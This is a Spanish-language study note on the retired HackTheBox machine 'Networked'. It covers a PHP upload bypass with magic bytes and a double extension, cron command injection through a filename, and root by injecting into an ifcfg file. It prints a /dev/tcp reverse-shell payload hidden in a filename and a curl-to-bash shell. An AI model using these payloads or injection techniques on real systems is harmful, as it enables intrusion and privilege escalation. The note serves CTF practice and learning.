---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Networked"
formato: máquina
leido: 
aliases:
  - HTB Networked
  - Networked
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-networked

## De qué va

Máquina **Networked** de HackTheBox (Linux, Media, retirada). Cadena **web → root** de manual OSCP: un backup filtra el código, el **upload** se evade con magic bytes + doble extensión, un **cron** inyecta por el nombre de archivo, y el root es **command injection en un ifcfg** de network-scripts.

## Cadena en una línea

`gobuster` → `/backup/backup.tar` con el código PHP → análisis caja blanca de `upload.php`/`lib.php` → **bypass** de `mime_content_type` (magic bytes PNG) + doble extensión `shell.php.png` → webshell `apache` → `check_attack.php` (cron de `guly` cada 3 min) ejecuta `rm` con el **nombre del archivo sin sanear** → shell `guly` → `sudo changename.sh` escribe un `ifcfg-guly` → **command injection** porque `ifup` hace *source* del archivo → `root`.

## Foothold — leak de código y bypass de upload

> **Técnica:** [[MOC - File upload]] · [[File upload bypass - matriz de referencia]] · [[File upload - archivos maliciosos - matriz de referencia]]
>
> 1. `/backup/backup.tar` trae `upload.php`, `photos.php`, `lib.php` → caja blanca. `check_file_type` valida por `mime_content_type` (magic bytes) y la extensión por **sufijo**, sin impedir doble extensión.
> 2. Webshell con **magic bytes PNG** al inicio + nombre `shell.php.png`. Apache ejecuta `.php` aunque haya sufijo. Vía `photos.php` saco la URL en `/uploads/`.
> 3. **Confirma:** `?cmd=whoami` → `apache`; reverse shell con `curl ...|bash`.

^foothold

## Lateral — command injection por nombre de archivo en cron

> **Técnica:** [[MOC - Command injection]] · [[Command injection - matriz de referencia]] · [[Abuso de cron]]
>
> 1. En `/home/guly`: `crontab.guly` corre `check_attack.php` cada 3 min como `guly`. El script hace `exec("nohup /bin/rm -f $path$value ...")` con `$value` = **nombre de archivo sin sanear**.
> 2. Creo un archivo en `/var/www/html/uploads/` cuyo nombre **es** el payload:
>    ```bash
>    touch '; bash -c "bash -i >& /dev/tcp/10.10.14.x/4445 0>&1" #'
>    ```
> 3. **Confirma:** el cron dispara → shell `guly`; `user.txt`.

^lateral

## Root — command injection en ifcfg (network-scripts)

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Command injection - matriz de referencia]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/local/sbin/changename.sh`. El script pide valores y los escribe en `/etc/sysconfig/network-scripts/ifcfg-guly`. La regex `^[a-zA-Z0-9_\ /-]+$` **permite espacios**.
> 2. En CentOS/RHEL, `ifup` hace *source* de los `ifcfg-*`. Inyecto en `NAME` un valor `algo /bin/bash`: al procesar `NAME=algo /bin/bash`, ejecuta la shell.
> 3. **Confirma:** `sudo changename.sh`, meto `x /bin/bash` en un campo → shell `root`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[File upload bypass - matriz de referencia]] · [[Command injection - matriz de referencia]] · [[Abuso de cron]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-networked`)
- [ ] Candidato a fila de matriz (`[[Command injection - matriz de referencia]]`): **nombre de archivo como vector de inyección** (archivo cuyo nombre entra sin sanear a `exec`/`system`).
- [ ] Candidato a zettel: **ifcfg/network-scripts source injection** (archivo que `ifup` incluye como shell). Enlace naranja arriba.

## Notas

Tres inyecciones encadenadas sobre la misma idea: **datos que terminan ejecutándose**. El bypass de upload combina los dos filtros clásicos (MIME por magic bytes, extensión por sufijo) en un solo payload. El root es el patrón menos obvio: un archivo de config que el sistema *sourcea*.
